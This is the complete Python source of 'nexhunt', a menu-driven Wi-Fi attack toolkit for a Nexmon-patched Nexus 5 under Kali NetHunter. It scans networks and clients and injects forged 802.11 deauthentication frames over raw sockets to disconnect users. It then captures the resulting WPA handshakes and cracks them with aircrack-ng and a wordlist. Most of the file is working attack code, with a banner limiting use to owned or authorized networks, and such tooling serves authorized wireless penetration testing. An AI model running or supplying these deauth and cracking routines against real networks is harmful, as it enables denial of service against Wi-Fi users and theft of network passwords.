#!/usr/bin/env python3
"""nexhunt - Nexmon-native Wi-Fi toolkit for Nexus 5 (BCM4339).

Bypasses aircrack's osdep layer (which fails SIOCSIWMODE on this driver) by
using raw AF_PACKET sockets for capture/injection and nexutil for radio
control. Run inside the Kali chroot as root, on the NetHunter terminal.

Pure functions (chanspec, build_deauth, parse_*, eapol_complete) are unit-
tested off-device. Everything that touches the radio is verified on-device.
"""

import atexit
import json
import os
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time

# --------------------------------------------------------------------------
# radio: constants
# --------------------------------------------------------------------------

NEXUTIL = "/system/xbin/nexutil"
SETPROP = "/system/bin/setprop"
GETPROP = "/system/bin/getprop"
SUPPLICANT_SVC = "p2p_supplicant"   # Android 6 combined station+p2p supplicant
BROADCAST = "ff:ff:ff:ff:ff:ff"
RADIOTAP = struct.pack("<BBHI", 0, 0, 8, 0)  # version, pad, len=8, present=0
DEFAULT_IFACE = "wlan0"
HANDSHAKE_DIR = "/root/handshakes"
LOG_DIR = "/root/nexhunt"
LOG_FILE = "/root/nexhunt/nexhunt.log"
# Second, user-facing copy of the log on the phone's Internal storage, so a
# beginner can open it in the Files app without entering the chroot. It's a
# plain-text ".txt" (not ".log") on purpose: Android has no default handler for
# .log, so tapping it does nothing, whereas .txt opens in Chrome / a text viewer.
# The lines are human-readable (one action per line), not JSON. Best-effort and
# independent of the canonical log above: on Android builds where the chroot can
# write /sdcard it just works; where FUSE blocks it (old Android 6), a raw
# bind-mount of the nethunter folder makes it writable (see docs/where-logs-are.md).
PUBLIC_LOG_DIR = "/sdcard/nethunter"
PUBLIC_LOG_FILE = "/sdcard/nethunter/nexhunt-log.txt"
PUBLIC_LOG_HEADER = "# nexhunt activity log - one line per action, newest at the bottom.\n"
REQUIRED_TOOLS = ["tcpdump", "editcap", "tshark", "aircrack-ng"]
# Per-tool "does it actually execute?" probe args (rc==127 means it does not).
TOOL_PROBE = {
    "tcpdump": ["--version"],
    "editcap": ["-h"],
    "tshark": ["-v"],
    "aircrack-ng": ["--help"],
}


def chanspec(channel):
    """2.4GHz 20MHz chanspec for a channel (1-14). Verified: ch1=0x1001."""
    if not 1 <= channel <= 14:
        raise ValueError("channel must be 1-14 (2.4GHz)")
    return 0x1000 + channel


def channel_supported(channel):
    """True if `channel` is in nexhunt's supported band (2.4GHz, ch 1-14). The
    BCM4339 monitor mode is only reliable on 2.4GHz here; 5GHz channels are
    skipped by the scanner, not crashed on."""
    try:
        return 1 <= int(channel) <= 14
    except (TypeError, ValueError):
        return False


# --------------------------------------------------------------------------
# inject: frame builders (pure)
# --------------------------------------------------------------------------

def mac_to_bytes(mac):
    """'94:6a:77:49:d5:65' -> 6 raw bytes."""
    return bytes.fromhex(mac.replace(":", ""))


def build_deauth(bssid, client=BROADCAST, reason=7):
    """Radiotap + 802.11 deauth. addr1=receiver(client), addr2/3=AP(bssid)."""
    fc = b"\xc0\x00"      # type=mgmt, subtype=deauth(12)
    dur = b"\x00\x00"
    seq = b"\x00\x00"
    return (RADIOTAP + fc + dur
            + mac_to_bytes(client)
            + mac_to_bytes(bssid)
            + mac_to_bytes(bssid)
            + seq + struct.pack("<H", reason))


# --------------------------------------------------------------------------
# capture: parsers (pure)
# --------------------------------------------------------------------------

def decode_ssid(ssid_field):
    """tshark emits wlan.ssid as hex on newer builds and as a plain string on
    older ones. Handle both: hex-decode only when the field is all-hex, even
    length, and yields printable text; otherwise treat it as already text."""
    if not ssid_field:
        return "<hidden>"
    s = ssid_field
    if len(s) % 2 == 0 and all(c in "0123456789abcdefABCDEF" for c in s):
        try:
            decoded = bytes.fromhex(s).decode("utf-8")
            if decoded.isprintable():
                return decoded
        except (ValueError, UnicodeDecodeError):
            pass
    return s


def _enc_label(privacy, rsn_version):
    if rsn_version:
        return "WPA2"
    if privacy == "1":
        return "WEP"
    return "Open"


def parse_aps(lines):
    """Beacon field-lines -> {bssid: {bssid, ssid, channel, signal, enc}}.
    Keeps the strongest-signal sighting per BSSID.
    Fields: bssid \\t ssid_hex \\t channel \\t signal \\t privacy \\t rsn_version"""
    aps = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 6:
            parts += [""] * (6 - len(parts))
        bssid, ssid_hex, chan, sig, privacy, rsn = parts[:6]
        if not bssid:
            continue
        try:
            signal = int(sig) if sig else -100
        except ValueError:
            signal = -100
        try:
            channel = int(chan) if chan else 0
        except ValueError:
            channel = 0
        prev = aps.get(bssid)
        if prev is None or signal > prev["signal"]:
            aps[bssid] = {
                "bssid": bssid,
                "ssid": decode_ssid(ssid_hex),
                "channel": channel,
                "signal": signal,
                "enc": _enc_label(privacy, rsn),
            }
    return aps


def _is_station(mac, bssid):
    return (mac and mac != bssid
            and not mac.startswith("ff:ff:ff")
            and not mac.startswith("01:00:5e")
            and not mac.startswith("33:33"))


def parse_clients(lines):
    """Data-frame field-lines (bssid \\t sa \\t da) -> {bssid: set(client_macs)}."""
    clients = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 3:
            continue
        bssid, sa, da = parts[:3]
        if not bssid:
            continue
        for mac in (sa, da):
            if _is_station(mac, bssid):
                clients.setdefault(bssid, set()).add(mac)
    return clients


# --------------------------------------------------------------------------
# handshake: EAPOL parsing (pure)
# --------------------------------------------------------------------------

def parse_eapol_msgnrs(lines):
    """EAPOL field-lines (bssid \\t msgnr) -> {bssid: set(int msgnr)}."""
    out = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 2 or not parts[0] or not parts[1]:
            continue
        try:
            n = int(parts[1])
        except ValueError:
            continue
        out.setdefault(parts[0], set()).add(n)
    return out


def eapol_complete(msgnrs):
    """Crackable WPA handshake needs M2 (SNonce+MIC) plus an ANonce (M1 or M3)."""
    return 2 in msgnrs and (1 in msgnrs or 3 in msgnrs)


# --------------------------------------------------------------------------
# radio: nexutil control (device I/O)
# --------------------------------------------------------------------------

class NexhuntError(Exception):
    """A must-succeed command returned nonzero. Carries the command, its return
    code (127=missing tool, 124=timeout), and the merged stdout+stderr output."""

    def __init__(self, cmd, rc, output):
        self.cmd = list(cmd)
        self.rc = rc
        self.output = output or ""
        Exception.__init__(self, "command failed (rc=%d): %s\n%s"
                           % (rc, " ".join(str(c) for c in self.cmd),
                              self.output))


def run(cmd, timeout=30):
    """Run a command list, return (rc, stdout+stderr). Never raises."""
    try:
        p = subprocess.run(cmd, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=timeout)
        return p.returncode, p.stdout.decode("utf-8", "replace")
    except subprocess.TimeoutExpired:
        return 124, ""
    except FileNotFoundError:
        return 127, ""


def run_checked(cmd, timeout=30):
    """Like run() but raise NexhuntError on any nonzero rc. Returns the merged
    output on success. Use for must-succeed calls; run() stays best-effort."""
    rc, out = run(cmd, timeout=timeout)
    if rc != 0:
        raise NexhuntError(cmd, rc, out)
    return out


def _nex(*args):
    return run([NEXUTIL, *args])


def _nex_checked(*args):
    """Checked nexutil call. Routes through _nex (not run_checked) so all radio
    reads/writes funnel through one place, and raises on any nonzero rc."""
    rc, out = _nex(*args)
    if rc != 0:
        raise NexhuntError([NEXUTIL, *args], rc, out)
    return out


# --------------------------------------------------------------------------
# log: structured events
# --------------------------------------------------------------------------

# Probed lazily (never at import) and cached: model from getprop, firmware from
# nexutil -V, tz from getprop. Tests may pre-seed this dict to keep
# _build_log_record pure.
_DEVICE_INFO = {"model": None, "firmware": None, "tz": None}


def _parse_firmware(text):
    """Pull the firmware string out of `nexutil -V` output.

    The first line is the platform ("platform Nexus 5"); the firmware sits on
    its own "firmware <ver>" line. Fall back to the first non-empty line so an
    unexpected format still yields something rather than "unknown".
    """
    first = ""
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        if not first:
            first = line
        if line.startswith("firmware "):
            return line[len("firmware "):].strip()
    return first


def _device_info():
    """Return {model, firmware}, probing once and caching the result."""
    if _DEVICE_INFO["model"] is None:
        rc, out = run([GETPROP, "ro.product.model"])
        _DEVICE_INFO["model"] = out.strip() if rc == 0 and out.strip() \
            else "unknown"
        rc, out = run([NEXUTIL, "-V"])
        _DEVICE_INFO["firmware"] = _parse_firmware(out) \
            if rc == 0 and out.strip() else "unknown"
    return _DEVICE_INFO


def _phone_timezone():
    """The phone's timezone name (e.g. 'America/New_York') from getprop, or ''
    if unavailable. Cached."""
    if _DEVICE_INFO["tz"] is None:
        rc, out = run([GETPROP, "persist.sys.timezone"])
        _DEVICE_INFO["tz"] = out.strip() if rc == 0 and out.strip() else ""
    return _DEVICE_INFO["tz"]


def _apply_phone_timezone():
    """Point this process's clock at the phone's timezone so log timestamps read
    in local time instead of the chroot's UTC. Safe no-op when the tz is unknown
    or the platform lacks tzset(). Call once from an entry point, not at import."""
    tz = _phone_timezone()
    if tz and hasattr(time, "tzset"):
        os.environ["TZ"] = tz
        time.tzset()
    return tz


def _build_log_record(action, result, failure_reason="", channel=None,
                      interface=DEFAULT_IFACE, path=None, clock=time.time):
    """Pure builder for one log record. `clock` is injectable for tests."""
    info = _device_info()
    return {
        "timestamp": clock(),
        "device": info["model"],
        "firmware": info["firmware"],
        "interface": interface,
        "channel": channel,
        "action": action,
        "result": result,
        "failure_reason": failure_reason,
        "path": path,
    }


def _human_log_line(record, localtime=time.localtime):
    """Format one record as a readable line for the phone-visible .txt log, e.g.
    "2026-08-02 13:45:03  scan       ok         ch6". `localtime` is injectable
    so tests are timezone-independent."""
    stamp = time.strftime("%Y-%m-%d %H:%M:%S", localtime(record["timestamp"]))
    parts = ["%s  %-10s %-11s" % (stamp, record["action"], record["result"])]
    if record.get("channel") is not None:
        parts.append("ch%s" % record["channel"])
    if record.get("path"):
        parts.append(record["path"])
    if record.get("failure_reason"):
        parts.append("- %s" % record["failure_reason"])
    return " ".join(parts).rstrip() + "\n"


def _append_log(directory, path, line, header=""):
    """Append one line to `path`, creating `directory` first and writing `header`
    once if the file does not exist yet. Best-effort: swallow OSError so a
    read-only or unreachable target never breaks a flow."""
    try:
        os.makedirs(directory, exist_ok=True)
        new = header and not os.path.exists(path)
        with open(path, "a") as f:
            if new:
                f.write(header)
            f.write(line)
        return True
    except OSError:
        return False


def log_event(action, result, failure_reason="", channel=None,
              interface=DEFAULT_IFACE, path=None):
    """Record one event in two places: a machine-readable JSON line in the
    canonical chroot log, and a human-readable line in the phone-visible .txt on
    Internal storage (so it shows up, and opens, in the Files app). Also print a
    short line to the console. All best-effort; never raises."""
    record = _build_log_record(action, result, failure_reason, channel,
                               interface, path)
    print("[log] %s: %s" % (action, failure_reason or result))
    _append_log(LOG_DIR, LOG_FILE, json.dumps(record) + "\n")
    _append_log(PUBLIC_LOG_DIR, PUBLIC_LOG_FILE, _human_log_line(record),
                header=PUBLIC_LOG_HEADER)


def set_channel(channel):
    """Set the 2.4GHz channel. Nexmon builds differ in what they honor:
    WLC_SET_CHANNEL (ioctl 30, channel number) works on most; a few only
    accept a raw chanspec write. Send BOTH — the harmless one is a no-op that
    may itself return nonzero, so raise only when both writes fail (a truly
    dead radio); a single no-op failure must not count as an error."""
    cs = chanspec(channel)
    rc1, out1 = _nex("-s30", "-i", "-v" + str(channel))          # WLC_SET_CHANNEL
    rc2, out2 = _nex("-s0x1001", "-v0x%x" % cs)                  # raw chanspec
    if rc1 != 0 and rc2 != 0:
        raise NexhuntError([NEXUTIL, "set_channel", str(channel)],
                           rc2, out1 + out2)


def monitor_on():
    """Enable monitor mode (nexutil -m2) and verify the read-back is 2."""
    _nex_checked("-m2")
    if monitor_state() != "2":
        raise NexhuntError([NEXUTIL, "-m2"], 1,
                           "monitor mode not active after enable (read != 2)")


def monitor_off():
    """Return the chip to managed mode. Returns the rc (restore needs it)."""
    rc, _out = _nex("-m0")
    return rc


def monitor_state():
    rc, out = _nex("-m")
    return "2" if "monitor: 2" in out else "0"


def ensure_monitor(channel):
    """Set the channel FIRST, then only re-assert monitor if it actually
    dropped. On builds where monitor persists across a chanspec write this
    never touches monitor (channel preserved); when it did drop we re-enable
    and re-apply the channel last (the monitor toggle can reset it)."""
    set_channel(channel)
    if monitor_state() != "2":
        monitor_on()
        set_channel(channel)


def restore_wifi(verbose=True, quick_wait=24):
    """Return the firmware to managed mode and nudge Android to reassociate.

    `svc`/`cmd` abort inside the chroot (they need the Android runtime), so we
    cannot force a fast Wi-Fi toggle. We return the chip to managed mode
    (`nexutil -m0`, instant) and restart the supplicant via the init property
    service (`setprop ctl.restart`, which DOES work from the chroot). Android's
    framework then re-establishes the link on its own — slow from the chroot
    (~1-2 min) and not forceable faster from here. We kick it, check briefly,
    and tell the user the truth instead of hanging the exit babysitting it.

    Returns {"ok": bool, "states": [...], "failure_reason": str}. `states` is
    the ordered list of steps that succeeded, drawn from: monitor_disabled,
    interface_up, supplicant_restarted, and then either connectivity_verified
    or restoration_incomplete."""
    states = []
    failure_reason = ""

    rc = monitor_off()
    if rc == 0:
        states.append("monitor_disabled")
    elif not failure_reason:
        failure_reason = "monitor_off failed (rc=%d)" % rc

    rc, _o = run(["ip", "link", "set", DEFAULT_IFACE, "up"])
    if rc == 0:
        states.append("interface_up")
    elif not failure_reason:
        failure_reason = "interface_up failed (rc=%d)" % rc

    rc, _o = run([SETPROP, "ctl.restart", SUPPLICANT_SVC])  # nudge reassociate
    if rc == 0:
        states.append("supplicant_restarted")
    elif not failure_reason:
        failure_reason = "supplicant_restart failed (rc=%d)" % rc

    waited = 0
    connected = False
    while waited < quick_wait:
        time.sleep(3)
        waited += 3
        rc, _o = run(["ping", "-c1", "-W2", "8.8.8.8"])
        if rc == 0:
            connected = True
            break

    if connected:
        states.append("connectivity_verified")
        if verbose:
            print("[+] wifi restored (%ds)" % waited)
    else:
        states.append("restoration_incomplete")
        if not failure_reason:
            failure_reason = "connectivity not verified in %ds" % quick_wait
        if verbose:
            print("[*] monitor off; Wi-Fi is reconnecting in the background "
                  "(~1-2 min from the chroot).")
            print("    To force it instantly, toggle Wi-Fi in Quick Settings.")

    log_event("restore", "ok" if connected else "incomplete", failure_reason,
              interface=DEFAULT_IFACE)
    return {"ok": connected, "states": states,
            "failure_reason": failure_reason}


# --------------------------------------------------------------------------
# inject: raw-socket injection (device I/O)
# --------------------------------------------------------------------------

def deauth(bssid, client=BROADCAST, count=64, iface="wlan0"):
    """Send `count` deauth frames via raw AF_PACKET (bypasses osdep).
    Returns frames sent. Caller must have monitor on + channel set."""
    frame = build_deauth(bssid, client)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 0)
    try:
        s.bind((iface, 0))
        sent = 0
        for _ in range(count):
            s.send(frame)
            sent += 1
        return sent
    finally:
        s.close()


# --------------------------------------------------------------------------
# capture: scan pipeline (device I/O)
# --------------------------------------------------------------------------

TSHARK_AP_FIELDS = [
    "-e", "wlan.bssid", "-e", "wlan.ssid", "-e", "wlan.ds.current_channel",
    "-e", "radiotap.dbm_antsignal", "-e", "wlan.fixed.capabilities.privacy",
    "-e", "wlan.rsn.version",
]
TSHARK_CLIENT_FIELDS = ["-e", "wlan.bssid", "-e", "wlan.sa", "-e", "wlan.da"]


def _tshark(pcap, display_filter, fields):
    cmd = ["tshark", "-r", pcap, "-Y", display_filter, "-T", "fields", *fields]
    rc, out = run(cmd, timeout=60)
    # A missing binary (127) or a timeout (124) is a real failure and must be
    # distinguishable from "ran fine, captured no matching frames" (rc 0, empty
    # output). Raise on the former; return [] for the latter.
    if rc in (124, 127):
        raise NexhuntError(cmd, rc, out)
    # run() merges stderr, so tshark's "Running as user root" warning can leak
    # in. Real field rows are tab-separated (we always request 2+ fields); keep
    # only those.
    return [ln for ln in out.splitlines() if "\t" in ln]


# Nexmon builds vary: some prepend radiotap headers to monitor frames, some
# deliver plain 802.11. The raw capture is always tagged EN10MB, so we must
# re-tag it to a decodable 802.11 link type before parsing. We detect which by
# PEEKING at the first captured frame's bytes (deterministic), not by trial —
# a radiotap frame begins 0x00 0x00 (version, pad); a plain 802.11 frame begins
# with the frame-control byte (e.g. 0x80 for a beacon). Cached once confirmed.
_ENCAP = {"tag": None}
_DEFAULT_ENCAP = "ieee-802-11"


def _peek_encap(raw):
    """Return the link-type tag by inspecting the first captured frame, or None
    if the capture is empty (so detection is retried on a later, fuller one).
    A classic pcap is a 24-byte global header + 16-byte record header, then the
    frame bytes."""
    try:
        with open(raw, "rb") as f:
            f.read(40)
            first = f.read(2)
    except OSError:
        return None
    if len(first) < 2:
        return None
    if first[0] == 0 and first[1] == 0:
        return "ieee-802-11-radiotap"
    return "ieee-802-11"


def convert(raw, out):
    """Re-tag an EN10MB monitor capture to a decodable 802.11 pcap. editcap is
    a must-succeed step, so it goes through run_checked (raises on failure)."""
    tag = _ENCAP["tag"] or _peek_encap(raw)
    if tag is None:
        tag = _DEFAULT_ENCAP          # empty capture: harmless default, no cache
    else:
        _ENCAP["tag"] = tag           # cache the confirmed detection
    run_checked(["editcap", "-T", tag, raw, out])
    return out


def _pcap_ready(path):
    """True once the file is larger than a bare 24-byte pcap global header,
    i.e. at least one record has landed. Guards against reading a torn tail."""
    try:
        return os.path.getsize(path) > 24
    except OSError:
        return False


def _stop_proc(proc, timeout=5):
    """Terminate a subprocess, wait, escalate to kill on timeout, and reap it
    so no zombie/tcpdump is left behind. Best-effort; never raises."""
    if proc is None:
        return
    try:
        proc.terminate()
        try:
            proc.wait(timeout)
        except subprocess.TimeoutExpired:
            proc.kill()
            try:
                proc.wait(timeout)
            except subprocess.TimeoutExpired:
                pass
    except Exception:
        pass


def grab(channel, dwell, scratch):
    """Capture `dwell` seconds on `channel`; return path to a decodable pcap,
    or None if nothing usable was captured."""
    ensure_monitor(channel)
    raw = os.path.join(scratch, "cap.pcap")
    rt = os.path.join(scratch, "cap_rt.pcap")
    run(["timeout", str(dwell), "tcpdump", "-i", DEFAULT_IFACE, "-Z", "root",
         "-w", raw], timeout=dwell + 10)
    if not _pcap_ready(raw):
        return None
    return convert(raw, rt)


def scan(channels=range(1, 12), dwell=3):
    """Hop channels, return (aps_dict, clients_dict). Requires monitor on."""
    all_ap_lines, all_client_lines = [], []
    scratch = tempfile.mkdtemp(prefix="nexhunt_")
    try:
        for ch in channels:
            if not channel_supported(ch):
                # 5GHz (or garbage) channel: skip cleanly instead of letting
                # chanspec() raise ValueError and abort the whole sweep.
                log_event("scan", "skipped",
                          "unsupported channel (2.4GHz only)", channel=ch)
                continue
            try:
                rt = grab(ch, dwell, scratch)
            except NexhuntError as e:
                # A single hop's radio write (or convert) failed; log and skip
                # it rather than aborting the whole sweep.
                log_event("scan", "error", str(e), channel=ch)
                continue
            if rt is None:
                continue
            all_ap_lines += _tshark(rt, "wlan.fc.type_subtype==0x0008",
                                    TSHARK_AP_FIELDS)
            all_client_lines += _tshark(rt, "wlan.fc.type==2",
                                        TSHARK_CLIENT_FIELDS)
    finally:
        shutil.rmtree(scratch, ignore_errors=True)
    return parse_aps(all_ap_lines), parse_clients(all_client_lines)


# --------------------------------------------------------------------------
# handshake: capture flow (device I/O)
# --------------------------------------------------------------------------

def _safe_name(ssid):
    return "".join(c if c.isalnum() else "_" for c in ssid)[:24] or "hidden"


def _handshake_present(raw, scratch, bssid):
    """Snapshot the in-progress capture and report whether a crackable 4-way is
    present for `bssid`. Tolerates a torn tail: a NexhuntError from the snapshot
    convert means the pcap is mid-write, so we treat it as 'not yet' and let the
    caller retry on the next poll."""
    if not _pcap_ready(raw):
        return False
    rt = os.path.join(scratch, "hs_rt.pcap")
    try:
        convert(raw, rt)
    except NexhuntError:
        return False
    lines = _tshark(rt, "eapol",
                    ["-e", "wlan.bssid", "-e", "wlan_rsna_eapol.keydes.msgnr"])
    msgnrs = parse_eapol_msgnrs(lines).get(bssid, set())
    return eapol_complete(msgnrs)


def capture_handshake(ap, client=BROADCAST, timeout_s=60, deauth_burst=30):
    """Set channel, capture, deauth to force reconnect, poll for a complete
    4-way. Returns saved pcap path on success, else None. `ap` is a parse_aps
    record (needs bssid, channel, ssid). Guarantees the scratch dir is removed
    and tcpdump is stopped on every exit path."""
    os.makedirs(HANDSHAKE_DIR, exist_ok=True)
    scratch = tempfile.mkdtemp(prefix="nexhunt_hs_")
    raw = os.path.join(scratch, "hs.pcap")
    proc = None
    try:
        ensure_monitor(ap["channel"])
        try:
            proc = subprocess.Popen(
                ["tcpdump", "-i", DEFAULT_IFACE, "-U", "-Z", "root", "-w", raw],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except FileNotFoundError:
            log_event("handshake", "error", "tcpdump not found",
                      channel=ap["channel"])
            return None
        time.sleep(1)
        deauth(ap["bssid"], client, count=deauth_burst)
        deadline = time.time() + timeout_s
        while time.time() < deadline:
            time.sleep(3)
            if _handshake_present(raw, scratch, ap["bssid"]):
                # Stop tcpdump BEFORE the definitive convert so the whole-file
                # read is of a settled, complete pcap.
                _stop_proc(proc)
                out = os.path.join(HANDSHAKE_DIR,
                                   "%s_%d.pcap" % (_safe_name(ap["ssid"]),
                                                   int(time.time())))
                convert(raw, out)
                return out
        return None
    finally:
        _stop_proc(proc)
        shutil.rmtree(scratch, ignore_errors=True)


# --------------------------------------------------------------------------
# crack: aircrack-ng (device I/O)
# --------------------------------------------------------------------------

def crack(pcap, wordlist):
    """Run aircrack-ng against pcap+wordlist. Returns the key if found, else
    None. Streams aircrack output to the terminal."""
    if not os.path.exists(pcap):
        print("[!] no such capture: %s" % pcap)
        return None
    if not os.path.exists(wordlist):
        print("[!] no such wordlist: %s" % wordlist)
        return None
    proc = subprocess.Popen(["aircrack-ng", pcap, "-w", wordlist],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    key = None
    for raw in proc.stdout:
        line = raw.decode("utf-8", "replace")
        print(line, end="")
        if "KEY FOUND" in line:
            start = line.find("[")
            end = line.find("]")
            if start != -1 and end != -1:
                key = line[start + 1:end].strip()
    proc.wait()
    return key


# --------------------------------------------------------------------------
# preflight + safety
# --------------------------------------------------------------------------

def _free_mb(path):
    """Free megabytes on the filesystem holding `path`."""
    st = os.statvfs(path)
    return st.f_bavail * st.f_frsize // (1024 * 1024)


def _dir_writable(path):
    """True if we can create the dir and write+remove a probe file in it."""
    try:
        os.makedirs(path, exist_ok=True)
        probe = os.path.join(path, ".nexhunt_write_test")
        with open(probe, "w") as f:
            f.write("x")
        os.remove(probe)
        return True
    except OSError:
        return False


def _check_monitor_roundtrip():
    """Enable monitor, read it back, disable. True only if read-back was 2."""
    try:
        monitor_on()
        ok = monitor_state() == "2"
    except NexhuntError:
        ok = False
    finally:
        monitor_off()
    return ok


def preflight(check_monitor=True):
    """Return list of problems; empty means good to go. Checks not just that
    tools are present but that they actually execute, that the interface and
    property services exist, that the capture dir is writable with disk to
    spare, and (unless check_monitor is False) that a monitor enable/read/
    disable round-trip works. Pass check_monitor=False to skip radio mutation
    (tests, selftest)."""
    problems = []
    if os.geteuid() != 0:
        problems.append("must run as root")
    if not os.path.exists("/sys/class/net/" + DEFAULT_IFACE):
        problems.append("interface %s not present" % DEFAULT_IFACE)
    if not os.path.exists(NEXUTIL):
        problems.append("nexutil not found at %s (is /system mounted?)" % NEXUTIL)
    else:
        rc, _o = run([NEXUTIL, "-V"])
        if rc == 127:
            problems.append("nexutil will not execute")
    if not os.path.exists(SETPROP):
        problems.append("setprop not found at %s" % SETPROP)
    for t in REQUIRED_TOOLS:
        if shutil.which(t) is None:
            problems.append("missing tool: %s" % t)
        else:
            rc, _o = run([t, *TOOL_PROBE.get(t, ["--version"])])
            if rc == 127:
                problems.append("tool will not execute: %s" % t)
    if not _dir_writable(HANDSHAKE_DIR):
        problems.append("capture dir not writable: %s" % HANDSHAKE_DIR)
    else:
        free_mb = _free_mb(HANDSHAKE_DIR)
        if free_mb < 50:
            problems.append("low disk: %d MB free" % free_mb)
    if check_monitor and not _check_monitor_roundtrip():
        problems.append("monitor mode round-trip failed")
    return problems


def storage_ok():
    return os.path.isdir("/sdcard/DCIM")


def on_exit():
    print("\n[*] restoring wifi...")
    restore_wifi()
    if not storage_ok():
        print("[!] storage FUSE down. Fix: setprop ctl.restart vold")


def banner():
    print("=" * 48)
    print(" nexhunt - Nexmon Wi-Fi toolkit (wlan0/BCM4339)")
    print(" For networks you OWN or are authorized to test.")
    print("=" * 48)


# --------------------------------------------------------------------------
# ui: menus
# --------------------------------------------------------------------------

def _menu(title, options):
    """options: list of (label, callable). Loops until Back (0)."""
    while True:
        print("\n-- %s --" % title)
        for i, (label, _fn) in enumerate(options, 1):
            print("  %d) %s" % (i, label))
        print("  0) Back")
        choice = input("> ").strip()
        if choice == "0":
            return
        try:
            idx = int(choice) - 1
        except (ValueError, IndexError):
            print("[!] pick a number from the list")
            continue
        if 0 <= idx < len(options):
            try:
                options[idx][1]()
            except NexhuntError as e:
                # A must-succeed command failed; log it, tell the user, and
                # keep the app alive so wifi still gets restored on exit.
                log_event("menu", "error", str(e))
                print("[!] %s" % e)
        else:
            print("[!] pick a number from the list")


class Session:
    def __init__(self):
        self.aps = {}
        self.clients = {}

    def do_scan(self):
        monitor_on()
        print("[*] scanning ch 1-11 ...")
        self.aps, self.clients = scan()
        log_event("scan", "ok")
        print("[+] %d APs, %d with clients" % (len(self.aps), len(self.clients)))

    def _ap_list(self):
        return sorted(self.aps.values(), key=lambda a: a["signal"], reverse=True)

    def do_targets(self):
        if not self.aps:
            print("[!] run a scan first")
            return
        rows = self._ap_list()
        print("\n  #  SSID                  CH  PWR  ENC")
        for i, a in enumerate(rows, 1):
            print("  %-2d %-20s %3d %4d  %s"
                  % (i, a["ssid"][:20], a["channel"], a["signal"], a["enc"]))
        sel = input("target #> ").strip()
        try:
            ap = rows[int(sel) - 1]
        except (ValueError, IndexError):
            print("[!] invalid")
            return
        self._target_menu(ap)

    def _clients_of(self, ap):
        return sorted(self.clients.get(ap["bssid"], set()))

    def _pick_client(self, ap):
        cs = self._clients_of(ap)
        if not cs:
            return None
        print("  0) all clients (broadcast)")
        for i, c in enumerate(cs, 1):
            print("  %d) %s" % (i, c))
        sel = input("client #> ").strip()
        if sel == "0" or not sel:
            return None
        try:
            return cs[int(sel) - 1]
        except (ValueError, IndexError):
            return None

    def _target_menu(self, ap):
        def cap():
            cl = self._pick_client(ap)
            monitor_on()
            path = capture_handshake(ap, cl or BROADCAST)
            log_event("capture", "ok" if path else "none",
                      channel=ap["channel"], path=path)
            print("[+] saved %s" % path if path else "[!] no handshake, retry")

        def deauth_action():
            cl = self._pick_client(ap)
            tgt = cl or BROADCAST
            print("Deauth %s / client %s" % (ap["ssid"], tgt))
            if input("confirm (y/N)> ").strip().lower() != "y":
                return
            monitor_on()
            n = deauth(ap["bssid"], tgt, count=128)
            log_event("deauth", "ok", channel=ap["channel"])
            print("[+] sent %d deauth frames" % n)

        def show_clients():
            cs = self._clients_of(ap)
            print("clients:", ", ".join(cs) if cs else "(none seen)")

        _menu("%s  %s  ch%d" % (ap["ssid"], ap["bssid"], ap["channel"]),
              [("Capture handshake", cap),
               ("Deauth", deauth_action),
               ("Show clients", show_clients)])

    def do_crack(self):
        os.makedirs(HANDSHAKE_DIR, exist_ok=True)
        try:
            entries = os.listdir(HANDSHAKE_DIR)
        except OSError:
            entries = []
        pcaps = [f for f in entries if f.endswith(".pcap")]
        if not pcaps:
            print("[!] no captures in %s" % HANDSHAKE_DIR)
            return
        for i, f in enumerate(pcaps, 1):
            print("  %d) %s" % (i, f))
        sel = input("capture #> ").strip()
        try:
            pcap = os.path.join(HANDSHAKE_DIR, pcaps[int(sel) - 1])
        except (ValueError, IndexError):
            print("[!] invalid")
            return
        wl = input("wordlist path> ").strip()
        key = crack(pcap, wl)
        log_event("crack", "ok" if key else "none", path=pcap)
        print("[+] KEY: %s" % key if key else "[!] not found")


def main():
    _apply_phone_timezone()   # log timestamps in the phone's local time
    problems = preflight()
    if problems:
        print("Preflight failed:")
        for p in problems:
            print("  - %s" % p)
        sys.exit(1)
    banner()
    atexit.register(on_exit)
    s = Session()
    _menu("main", [
        ("Scan for networks", s.do_scan),
        ("Targets", s.do_targets),
        ("Crack a handshake", s.do_crack),
    ])


def _log_location_hint():
    """Human hint about where the log was written, preferring the phone-visible
    copy on Internal storage when it exists."""
    if os.path.exists(PUBLIC_LOG_FILE):
        return "Files app > Internal storage > nethunter > nexhunt-log.txt " \
            "(tap to open; %s)" % PUBLIC_LOG_FILE
    return "%s  (inside the chroot; not visible to the Files app)" % LOG_FILE


def selftest():
    """--selftest: quick on-device checks. Restores wifi at the end. The
    monitor round-trip is exercised explicitly below, so preflight skips it."""
    _apply_phone_timezone()   # log timestamps in the phone's local time
    print("preflight:", preflight(check_monitor=False) or "OK")
    monitor_on()
    print("monitor:", monitor_state())
    monitor_off()
    print("[*] restoring wifi")
    result = restore_wifi()
    print("restore states:", " -> ".join(result["states"]))
    if result["failure_reason"]:
        print("restore note:", result["failure_reason"])
    print("log:", _log_location_hint())


VERSION = "1.0.0"

USAGE = """nexhunt %s - Nexmon-native Wi-Fi toolkit (BCM4339 / Nexus 5)

Usage:
  python3 nexhunt [--selftest] [--help] [--version]

  (no args)    launch the interactive menu (scan / handshake / deauth / crack)
  --selftest   quick on-device checks (preflight + monitor mode), then restore
  --version    print version and exit
  --help       print this help and exit

Run as root, inside the Kali NetHunter chroot.
For networks you OWN or are authorized to test. See SECURITY.md.
Docs: https://github.com/USER/nexhunt
""" % VERSION


if __name__ == "__main__":
    arg = sys.argv[1] if len(sys.argv) > 1 else ""
    if arg in ("--help", "-h"):
        print(USAGE)
    elif arg in ("--version", "-V"):
        print("nexhunt %s" % VERSION)
    elif arg == "--selftest":
        selftest()
    else:
        try:
            main()
        except KeyboardInterrupt:
            pass  # atexit handles restore
